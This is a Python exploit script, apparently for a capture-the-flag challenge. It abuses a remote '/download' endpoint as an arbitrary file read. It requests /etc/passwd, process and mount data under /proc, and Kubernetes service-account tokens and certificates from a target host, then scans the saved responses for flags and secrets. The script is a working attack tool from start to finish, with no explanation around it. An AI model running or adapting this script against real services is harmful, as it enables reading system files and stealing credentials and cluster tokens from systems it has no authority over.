#!/usr/bin/env python3
import base64
import json
import os
import subprocess

BASE = "https://c2-www-web-where.whale-tw.com"
OUT = os.path.join(os.path.dirname(__file__), "runtime_metadata_probe.json")


def curl_post_download(filename, timeout=6):
    body = json.dumps({"filename": filename})
    cmd = [
        "curl",
        "-skS",
        "--http1.1",
        "-m",
        str(timeout),
        "-D",
        "-",
        "-o",
        "-",
        "-w",
        "\nCURL_HTTP_CODE:%{http_code}\n",
        "-X",
        "POST",
        "-H",
        "Content-Type: application/json",
        "--data-binary",
        body,
        BASE + "/download",
    ]
    p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    raw = p.stdout
    status = None
    marker = b"\nCURL_HTTP_CODE:"
    if marker in raw:
        raw, suffix = raw.rsplit(marker, 1)
        try:
            status = int(suffix.strip().splitlines()[0])
        except Exception:
            pass
    sep = raw.find(b"\r\n\r\n")
    data = raw[sep + 4 :] if sep >= 0 else raw
    text = data.decode("utf-8", "replace")
    return {
        "path": filename,
        "returncode": p.returncode,
        "status": status,
        "len": len(data),
        "body_text": text[:20000],
        "body_b64": base64.b64encode(data).decode(),
        "stderr": p.stderr.decode("utf-8", "replace"),
    }


def main():
    paths = [
        "/proc/self/mountinfo",
        "/proc/self/mounts",
        "/proc/self/cgroup",
        "/proc/self/status",
        "/proc/self/limits",
        "/proc/self/smaps_rollup",
        "/proc/self/cmdline",
        "/proc/1/cmdline",
        "/proc/1/mountinfo",
        "/etc/mtab",
        "/etc/fstab",
        "/etc/os-release",
        "/etc/passwd",
        "/run/secrets/kubernetes.io/serviceaccount/token",
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/var/run/secrets/kubernetes.io/serviceaccount/namespace",
        "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt",
        "/proc/sys/kernel/core_pattern",
        "/proc/sys/kernel/yama/ptrace_scope",
    ]
    results = [curl_post_download(p) for p in paths]
    interesting = []
    needles = ["flag", "secret", "shm", "overlay", "workdir", "upperdir", "NHNC{", "/app", "node"]
    for r in results:
        lower = r["body_text"].lower()
        hits = [n for n in needles if n.lower() in lower]
        if r["status"] == 200 and hits:
            interesting.append({"path": r["path"], "hits": hits, "preview": r["body_text"][:2000]})
    out = {"base": BASE, "results": results, "interesting": interesting}
    with open(OUT, "w") as f:
        json.dump(out, f, indent=2)
    print(json.dumps({"out": OUT, "interesting": interesting}, indent=2))


if __name__ == "__main__":
    main()
